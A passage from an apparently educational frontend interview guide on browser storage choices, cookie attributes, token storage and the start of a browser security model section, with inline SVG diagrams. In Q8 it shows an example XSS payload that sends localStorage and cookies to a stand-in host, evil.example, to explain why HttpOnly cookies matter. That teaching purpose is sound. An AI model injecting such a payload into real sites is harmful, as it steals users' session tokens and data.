  <text fill="currentColor" font-size="12.5" font-weight="600" x="10" y="226" text-anchor="start">itself</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="84" y="62" width="148" height="96" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="158" y="91.6" text-anchor="middle">Plain cookie</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="158" y="106.6" text-anchor="middle">about 4 KB</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="158" y="121.6" text-anchor="middle">rides every request;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="158" y="136.6" text-anchor="middle">XSS can steal it</text>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="240" y="62" width="150" height="96" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="315" y="91.6" text-anchor="middle">HttpOnly cookie</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="315" y="106.6" text-anchor="middle">session ids, tokens</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="315" y="121.6" text-anchor="middle">XSS cannot read it;</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="315" y="136.6" text-anchor="middle">CSRF still applies</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="84" y="166" width="148" height="102" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="158" y="191.1" text-anchor="middle">localStorage</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="158" y="206.1" text-anchor="middle">sessionStorage</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="158" y="221.1" text-anchor="middle">IndexedDB</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="158" y="236.1" text-anchor="middle">Cache API</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="158" y="251.1" text-anchor="middle">XSS can steal it</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="240" y="166" width="150" height="102" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="315" y="221" text-anchor="middle">nothing here</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="290" text-anchor="middle">Add Secure and SameSite to the cookie on the right.</text>
</svg>
```

**Key terms**

- **Cookie** — a small (~4KB) key-value string the browser stores per-origin and auto-attaches to matching requests via the `Cookie` header.
- **`HttpOnly`** — cookie flag making the cookie unreadable from JavaScript (`document.cookie`); defends against XSS token theft.
- **`Secure`** — cookie only sent over HTTPS.
- **`SameSite`** — controls whether a cookie is sent on cross-site requests: `Strict` (never cross-site), `Lax` (top-level GET navigations only — the modern default), `None` (always, requires `Secure`).
- **`Domain`/`Path`** — scope: which host(s) and URL paths the cookie is sent to.
- **`Expires`/`Max-Age`** — lifetime; absent both = a *session cookie* deleted when the browser/tab session ends.
- **Server session** — server stores session state keyed by an opaque id; the id lives in a cookie.
- **Stateless token (JWT)** — self-contained signed token; server holds no session state but revocation is harder.
- **`localStorage`** — persistent (~5–10MB), synchronous, string-only, per-origin, JS-readable.
- **`sessionStorage`** — same API as `localStorage` but scoped to a single tab and cleared when it closes.
- **IndexedDB** — asynchronous, transactional, large-capacity, structured object store.
- **Cache API** — programmable store of `Request`/`Response` pairs, used by Service Workers for offline.

**Why interviewers ask this**

Storage choice is a security decision disguised as an API question. Junior signal: "I put the JWT in localStorage because it's easy." Senior signal: knows that localStorage is JS-readable and therefore XSS-exfiltratable, and reaches for an `HttpOnly` `Secure` `SameSite=Lax` cookie for the session, accepting the CSRF surface that cookies add and pairing it with anti-CSRF measures. It also probes performance awareness — a fat cookie set on your apex domain rides on every request to every subdomain including static assets, silently adding latency. And it tests whether you understand the browser's same-origin scoping of storage. Getting the storage-comparison table right, with the sent-to-server and XSS columns, is a strong senior tell.

**Common confusions**

- "Store the auth token in localStorage" — localStorage is readable by any script on the page, so an XSS bug leaks every user's token. Prefer `HttpOnly` cookies.
- "Cookies and localStorage are interchangeable" — only cookies are auto-sent to the server; only localStorage is invisible to the network. Different jobs.
- "`SameSite` fully stops CSRF" — `Lax` blocks most cross-site POSTs but not everything (top-level GETs still send it); defence in depth still matters.
- "localStorage is async" — it's **synchronous** and blocks the main thread; large reads/writes cause jank. IndexedDB is the async option.
- "sessionStorage is shared across tabs" — no, it's per-tab (per browsing context). localStorage is shared across tabs of the same origin.
- "HttpOnly cookies are safe from everything" — they resist XSS *reading*, but the cookie is still auto-sent, so CSRF and network interception (without `Secure`) remain concerns.

**What follows from this topic**

The XSS-vs-`HttpOnly` and CSRF-vs-`SameSite` threads lead straight into the Browser Security Model topic (and the Security primer). The "cookies ride every request" point connects to the HTTP/caching and web-performance material — cookie size is request overhead. IndexedDB and the Cache API reappear under Web APIs and Service Workers / offline. So this topic sits at the intersection of security and performance, and how you answer "where do I store the token" signals whether you think about both.

### Q1. What's the difference between a cookie and localStorage?

| | Cookie | localStorage |
|---|---|---|
| Sent to server | Yes, every matching request | No, client-only |
| JS-readable | Yes, unless `HttpOnly` | Always |
| Size | ~4KB | ~5–10MB |
| Expiry | `Expires`/`Max-Age`, or session | Until explicitly cleared |
| Scope | Domain + Path | Origin |
| API | `document.cookie` (string) or `Set-Cookie` | `localStorage.getItem/setItem` |

The load-bearing distinction: cookies are the only one the browser **sends to the server automatically**, which makes them the mechanism for auth/session state — but also means they cost bytes on every request and open a CSRF surface. localStorage never touches the network and is purely for client-side data.

### Q2. Walk through the important cookie attributes.

```http
Set-Cookie: sid=abc123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600
```

- **`HttpOnly`** — JS can't read it via `document.cookie`; blocks XSS token theft. Use for session cookies.
- **`Secure`** — only transmitted over HTTPS; prevents leaking over plaintext.
- **`SameSite`** — `Strict` (never cross-site), `Lax` (top-level navigations only, modern default), `None` (all contexts, requires `Secure`). Primary CSRF control.
- **`Domain`** — which host(s) get the cookie. Omit for host-only (safest); set to `example.com` to include subdomains.
- **`Path`** — URL-path scope (`/` = whole site).
- **`Expires` / `Max-Age`** — absolute date vs seconds-from-now. With neither, it's a *session cookie* removed when the browsing session ends.

A session token cookie should be `HttpOnly; Secure; SameSite=Lax` (or `Strict` if no cross-site flows) at minimum.

### Q3. Explain `SameSite` and each of its values.

`SameSite` controls whether the browser attaches a cookie to **cross-site** requests — the core defence against CSRF.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 238" role="img" aria-label="A grid of Strict, Lax and None against three kinds of request, showing which ones carry the cookie" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">SameSite: when is the cookie sent?</text>
  <text x="131" y="40" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">from your</text>
  <text x="131" y="55" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">own site</text>
  <text x="237" y="40" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">link click from</text>
  <text x="237" y="55" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">another site</text>
  <text x="343" y="40" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">cross-site POST</text>
  <text x="343" y="55" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">or subresource</text>
  <text x="14" y="85" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Strict</text>
  <rect x="84" y="64" width="94" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="131.0" y="84.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sent</text>
  <rect x="190" y="64" width="94" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="237.0" y="84.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">not sent</text>
  <rect x="296" y="64" width="94" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="343.0" y="84.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">not sent</text>
  <text x="14" y="127" text-anchor="start" font-size="12.5" font-weight="600" fill="var(--accent)">Lax</text>
  <rect x="84" y="106" width="94" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="131.0" y="126.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sent</text>
  <rect x="190" y="106" width="94" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="237.0" y="126.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sent</text>
  <rect x="296" y="106" width="94" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="4 3"/>
  <text x="343.0" y="126.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">not sent</text>
  <text x="14" y="169" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">None</text>
  <rect x="84" y="148" width="94" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="131.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sent</text>
  <rect x="190" y="148" width="94" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="237.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sent</text>
  <rect x="296" y="148" width="94" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="343.0" y="168.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sent</text>
  <text x="200" y="213" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Lax keeps links working and stops the forged POST.</text>
  <text x="200" y="230" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">None also needs Secure.</text>
</svg>
```

- **`Strict`** — never sent on any cross-site request, including when the user *clicks a link* from another site. Most secure, but the user arrives at your site "logged out" until they navigate internally.
- **`Lax`** — sent on **top-level GET navigations** (clicking a link to your site) but not on cross-site subresource requests or cross-site POSTs. The modern browser default. Good balance for session cookies.
- **`None`** — sent in all cross-site contexts; **requires `Secure`**. Needed for legitimate cross-site cookies (third-party embeds, SSO iframes).

`Lax` blocks the classic CSRF attack (a malicious site auto-submitting a cross-site POST) while keeping normal link navigation working, which is why it's the sensible default for auth cookies.

### Q4. Why can a large cookie hurt performance?

Because cookies are attached to **every matching request** — HTML, API calls, and crucially static assets like images, CSS, and JS on the same domain. A 3KB cookie set on `example.com` adds ~3KB of upload to *every one of those requests*, and request headers aren't compressed as aggressively as bodies (HPACK helps on HTTP/2 but repetition still costs).

Mitigations:
- Keep cookies tiny — store an opaque session id, not user data.
- Serve static assets from a **cookieless domain/subdomain** (or a CDN host the cookie isn't scoped to) so asset requests carry no cookie.
- Scope with `Domain`/`Path` so the cookie only rides requests that actually need it.

This is a real senior insight: an over-broad cookie silently taxes the whole site's request path.

### Q5. Where should you store an authentication token, and why?

**Preferred: an `HttpOnly`, `Secure`, `SameSite` cookie.** Reasoning:

- `HttpOnly` means an XSS payload *cannot read the token* — the single biggest risk with token storage. localStorage/sessionStorage are JS-readable, so any injected script exfiltrates every token.
- `Secure` keeps it off plaintext connections; `SameSite=Lax`/`Strict` cuts the CSRF surface that cookies otherwise introduce.

The trade-off you must name: cookies are auto-sent, so they're a CSRF vector — pair them with `SameSite` and, for state-changing requests, anti-CSRF tokens or a double-submit pattern.

**localStorage** is tempting (easy, avoids CSRF since it's not auto-sent) but its XSS exposure is usually the worse trade — one script-injection bug leaks all tokens. If you must (e.g. a token needed by JS for a cross-domain API), minimise XSS aggressively (CSP, escaping) and keep token lifetimes short.

### Q6. Compare localStorage, sessionStorage, cookies, IndexedDB, and the Cache API.

| | localStorage | sessionStorage | Cookies | IndexedDB | Cache API |
|---|---|---|---|---|---|
| Persistence | Until cleared | Per-tab, till close | `Max-Age`/session | Until cleared | Until cleared |
| Size | ~5–10MB | ~5–10MB | ~4KB | Large (100s MB+) | Large |
| Sync/async | Sync | Sync | Sync (`document.cookie`) | Async | Async (Promise) |
| Scope | Origin | Tab (browsing context) | Domain + Path | Origin | Origin |
| Sent to server | No | No | Yes, every request | No | No |
| Data shape | Strings | Strings | Strings | Structured objects | Request/Response |
| Security note | JS-readable (XSS) | JS-readable (XSS) | `HttpOnly` hides from JS | JS-readable | JS-readable |

Rule of thumb: small client-only key-value → local/sessionStorage; must reach the server automatically → cookie; large/structured/offline data → IndexedDB; cached HTTP responses for offline → Cache API (via a Service Worker).

### Q7. localStorage vs sessionStorage — when do you use each?

Identical API (`Storage`), different lifetime and scope:

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 246" role="img" aria-label="Each tab has its own sessionStorage while both share one localStorage" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">One origin, two tabs</text>
  <rect x="14" y="32" width="176" height="84" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="102" y="52" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Tab 1</text>
  <rect x="32" y="64" width="140" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="102.0" y="86.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sessionStorage</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="102.0,123.0 102.0,143.0"/>
  <path d="M102.0,150.0L98.0,143.0L106.0,143.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M102.0,116.0L106.0,123.0L98.0,123.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="210" y="32" width="176" height="84" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="298" y="52" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Tab 2</text>
  <rect x="228" y="64" width="140" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="298.0" y="86.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">sessionStorage</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="298.0,123.0 298.0,143.0"/>
  <path d="M298.0,150.0L294.0,143.0L302.0,143.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M298.0,116.0L302.0,123.0L294.0,123.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="14" y="150" width="372" height="36" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="200.0" y="172.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">localStorage: shared by both tabs</text>
  <text x="200" y="221" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Close tab 1 and its sessionStorage is gone.</text>
  <text x="200" y="238" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">localStorage survives, even a browser restart.</text>
</svg>
```

- **localStorage** — persists across tabs and browser restarts, shared by all tabs of the same origin. Use for data that should survive a reload/reopen: theme preference, a draft, a "seen this banner" flag.
- **sessionStorage** — scoped to a **single tab** and wiped when that tab closes; a second tab gets its own empty copy. Use for per-tab ephemeral state: a multi-step form's progress, a scroll position for this visit, a one-tab checkout flow.

Gotcha: opening a link in a new tab via "duplicate tab" copies sessionStorage, but a fresh tab to the same origin does not share it. Both are synchronous and string-only (`JSON.stringify` your objects).

### Q8. How does XSS turn JS-readable storage into a breach?

XSS runs attacker JavaScript in your origin's context — so it has the same access your own code does. Any store that JS can read is fully exposed:

```javascript
// Injected via an XSS hole:
fetch('https://evil.example/steal', {
  method: 'POST',
  body: JSON.stringify({
    ls: { ...localStorage },
    cookies: document.cookie,   // only NON-HttpOnly cookies appear here
  }),
});
```

Everything in `localStorage`, `sessionStorage`, and IndexedDB is readable; so are non-`HttpOnly` cookies. This is the concrete reason to keep session tokens in `HttpOnly` cookies — `document.cookie` simply won't include them, so the payload above captures nothing useful. Storage choice doesn't *prevent* XSS (fix that with escaping + CSP), but it decides how much an XSS bug can steal.

### Q9. What's the difference between a session cookie and a persistent cookie?

- **Session cookie** — has neither `Expires` nor `Max-Age`. The browser deletes it when the browsing session ends (typically when the browser closes — though "session restore" features can preserve it). Good for "log me out when I close the browser" semantics.
- **Persistent cookie** — has an `Expires` date or `Max-Age` seconds; survives restarts until that time. Good for "remember me" and long-lived preferences.

```http
Set-Cookie: sid=abc; HttpOnly            ← session cookie
Set-Cookie: sid=abc; HttpOnly; Max-Age=2592000  ← persists 30 days
```

Note "session cookie" (lifetime) is a different concept from a "session" (server-side auth state) — the terms overlap confusingly.

### Q10. Server-side sessions vs stateless JWTs — trade-offs?

**Server session** — server stores the session state (user id, roles) in memory/Redis/DB, keyed by an opaque id; only that id sits in the cookie.
- Easy **revocation** (delete the server record → instantly logged out).
- Server holds state → needs shared session storage to scale horizontally.
- Cookie stays tiny.

**Stateless JWT** — a signed token containing the claims themselves; server verifies the signature and trusts the payload, storing nothing.
- **Scales** trivially (no server state, any node can verify).
- **Revocation is hard** — a valid token works until it expires; you need short lifetimes + refresh tokens or a denylist (which reintroduces state).
- Larger, and must never be tampered-with (signature) — never put secrets in it (it's only base64, not encrypted).

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="A server session looks up an id in a store, a JWT is checked by signature with nothing stored" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Who holds the session state?</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Server session: the server remembers</text>
  <rect x="14" y="52" width="84" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="56.0" y="74.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Browser</text>
  <rect x="178" y="52" width="78" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="217.0" y="74.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Server</text>
  <rect x="312" y="52" width="76" height="36" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="350.0" y="74.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Store</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="98.0,70.0 171.0,70.0"/>
  <path d="M178.0,70.0L171.0,74.0L171.0,66.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="138" y="62" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">opaque id</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="263.0,70.0 305.0,70.0"/>
  <path d="M312.0,70.0L305.0,74.0L305.0,66.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M256.0,70.0L263.0,66.0L263.0,74.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="284" y="62" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">look up</text>
  <text x="14" y="108" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Delete the record: logged out at once.</text>
  <text x="14" y="146" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">JWT: the token carries the claims</text>
  <rect x="14" y="156" width="84" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="56.0" y="178.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Browser</text>
  <rect x="178" y="156" width="78" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="217.0" y="178.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Server</text>
  <rect x="312" y="156" width="76" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="350.0" y="178.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">no store</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="98.0,174.0 171.0,174.0"/>
  <path d="M178.0,174.0L171.0,178.0L171.0,170.0Z" fill="var(--accent)"/>
  <text x="138" y="166" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">signed token</text>
  <text x="217" y="208" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">checks the signature</text>
  <text x="14" y="228" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Any server can verify it, so it scales easily.</text>
  <text x="14" y="245" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">It stays valid until it expires: hard to revoke.</text>
</svg>
```

Common hybrid: short-lived JWT access token + server-tracked refresh token for revocability.

### Q11. Can JavaScript read an `HttpOnly` cookie? How do you work with it then?

No — `HttpOnly` cookies are absent from `document.cookie` by design. You never touch them in JS; you rely on the browser to **attach them automatically** to requests:

```javascript
// The session cookie rides along automatically for same-origin;
// use credentials:'include' for cross-origin (needs CORS to allow it).
fetch('/api/me', { credentials: 'include' })
  .then(r => r.json());
```

The server reads the cookie from the `Cookie` header and responds. This is the point: your JS orchestrates requests without ever handling the secret, so XSS can't lift it. If you need a value in JS *and* the server, use two cookies (or a non-`HttpOnly` companion), never downgrade the session cookie.

### Q12. What's a `__Host-` / `__Secure-` cookie prefix?

Cookie name prefixes the browser enforces to harden cookies:

- **`__Secure-`** — the cookie is rejected unless it's set with `Secure` over HTTPS.
- **`__Host-`** — stronger: requires `Secure`, no `Domain` attribute (host-only, so subdomains can't set/read it), and `Path=/`. This prevents a compromised or malicious subdomain from writing a cookie that your apex domain would trust.

```http
Set-Cookie: __Host-sid=abc; Secure; Path=/; HttpOnly; SameSite=Lax
```

They're a cheap defence against subdomain cookie-injection ("cookie tossing"). If the attributes don't match the prefix's rules, the browser silently ignores the `Set-Cookie`.

### Q13. Why is IndexedDB used over localStorage for large or structured data?

- **Async** — IndexedDB is non-blocking; localStorage is synchronous and stalls the main thread on big reads/writes (jank). For megabytes of data this matters.
- **Capacity** — hundreds of MB+ vs localStorage's ~5–10MB cap.
- **Structured** — stores real objects, blobs, and files with indexes and transactions; localStorage only stores strings, forcing `JSON.stringify`/`parse` round-trips.
- **Queryable** — indexes and cursors let you look up records without loading everything.

The cost is a clunkier, event/Promise-based API — most teams wrap it (idb, Dexie). Use it for offline datasets, cached API results, media, or anything you'd otherwise cram into localStorage and regret. localStorage stays fine for a handful of small flags.

### Q14. The `storage` event — what is it and what's a use case?

`localStorage` writes fire a `storage` event **in other tabs of the same origin** (not the tab that made the change):

```javascript
window.addEventListener('storage', (e) => {
  if (e.key === 'auth') location.reload(); // logged out elsewhere → sync this tab
});
```

Use cases: **cross-tab sync** — propagate logout, theme changes, or cart updates across all open tabs. It's a simple, dependency-free tab-to-tab channel (though `BroadcastChannel` is the more purpose-built modern API). Note it only fires for `localStorage` cross-tab, not for changes in the same tab.

### Q15. A cookie set on login isn't being sent on later API calls. What are the likely causes?

Walk the attributes and the request:

- **Cross-origin fetch without credentials** — `fetch` doesn't send cookies cross-origin unless `credentials: 'include'`, and the server must send `Access-Control-Allow-Credentials: true` with a specific (non-`*`) `Access-Control-Allow-Origin`.
- **`SameSite`** — a `Strict`/`Lax` cookie won't ride cross-site requests (e.g. your API on a different site); may need `SameSite=None; Secure`.
- **`Secure` over HTTP** — a `Secure` cookie is dropped on plaintext; check you're on HTTPS.
- **`Domain`/`Path` mismatch** — cookie scoped to `app.example.com` won't go to `api.example.com`; a `Path=/admin` cookie won't ride `/api` requests.
- **Expired** — `Max-Age` elapsed, or it was a session cookie and the session ended.

Diagnose in DevTools → Application → Cookies (attributes) and Network → the request's `Cookie` header.

### Q16. When would you deliberately choose the Cache API over the others?

The Cache API stores `Request`/`Response` pairs and is the storage layer for **Service Worker offline strategies**. Choose it when you want to serve actual HTTP responses without the network:

```javascript
// In a service worker — cache-first for static assets:
self.addEventListener('fetch', (e) => {
  e.respondWith(
    caches.match(e.request).then(hit => hit || fetch(e.request))
  );
});
```

Use it for: offline-capable apps (precache the app shell), fast repeat loads (cache-first for fonts/images/JS), and network-first-with-fallback for API data. It's not for arbitrary app state (use IndexedDB for that) — it's specifically for cached network responses. Together, Service Worker + Cache API + IndexedDB are the offline toolkit.

## Browser Security Model

### Summary

**What this topic covers**

How the browser isolates origins and the mechanisms that carefully relax that isolation — the defensive layer between your app and a hostile web. Three concern areas: (1) **isolation** — the same-origin policy (SOP), the foundation that stops `evil.example` reading your `bank.example` data, and CORS as the *controlled* relaxation of it; (2) **injection & confused-deputy attacks** — XSS and CSRF from the browser's perspective, each paired with its browser-side defence (CSP + output encoding for XSS; `SameSite` + anti-CSRF tokens for CSRF); and (3) **hardening headers & primitives** — CSP, `X-Frame-Options`/`frame-ancestors` for clickjacking, `iframe sandbox`, Subresource Integrity, and the mixed-content rule. The 16 questions go from "what is an origin" and "SOP vs CORS" warm-ups to senior scenarios like designing a CSP, reasoning about why a preflight fired, and choosing defences for a token. This is the browser-side companion to the Security primer — here we stay at the browser mechanism level and cross-reference the Security primer for the server/protocol depth.

**Mental model**

Start from one rule: **the same-origin policy** — script from one origin (scheme + host + port) can't read data from another origin. That's the wall. Everything else is either a *deliberate hole* in the wall (CORS lets a server opt specific origins in; `postMessage` lets frames talk across it) or a *defence for when the attacker gets code or requests through anyway*. Frame the whole topic as **risk → browser-side mitigation** pairs: XSS (attacker runs script in your origin) → output encoding + Content-Security-Policy; CSRF (attacker makes the browser send an authenticated request) → `SameSite` cookies + anti-CSRF tokens; clickjacking (your page framed invisibly) → `frame-ancestors`; compromised CDN → Subresource Integrity; downgraded assets → block mixed content; untrusted embed → `iframe sandbox`. The browser gives you these knobs; your job is to know which risk each one addresses and to layer them (defence in depth), because no single control is complete.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 330" role="img" aria-label="A cross-origin request reaches the server either way; without a CORS header the browser withholds the response from the script, with it the script can read" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">The browser blocks the read, not the send</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="42" width="104" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="62" y="58.6" text-anchor="middle">Script</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="62" y="73.6" text-anchor="middle">on a.example</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="148" y="42" width="104" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="58.6" text-anchor="middle">Browser</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="73.6" text-anchor="middle">enforces SOP</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="286" y="42" width="104" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="338" y="58.6" text-anchor="middle">Server</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="338" y="73.6" text-anchor="middle">at b.example</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="62,82 62,286"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="200,82 200,286"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="338,82 338,286"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="62,112 190,112"/>
  <path fill="currentColor" fill-opacity=".8" d="M198,112L190,116.5L190,107.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="131" y="104" text-anchor="middle">fetch</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="200,112 328,112"/>
  <path fill="currentColor" fill-opacity=".8" d="M336,112L328,116.5L328,107.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="104" text-anchor="middle">sent</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="338,146 210,146"/>
  <path fill="currentColor" fill-opacity=".8" d="M202,146L210,141.5L210,150.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="138" text-anchor="middle">200, data</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="200,146 146,146"/>
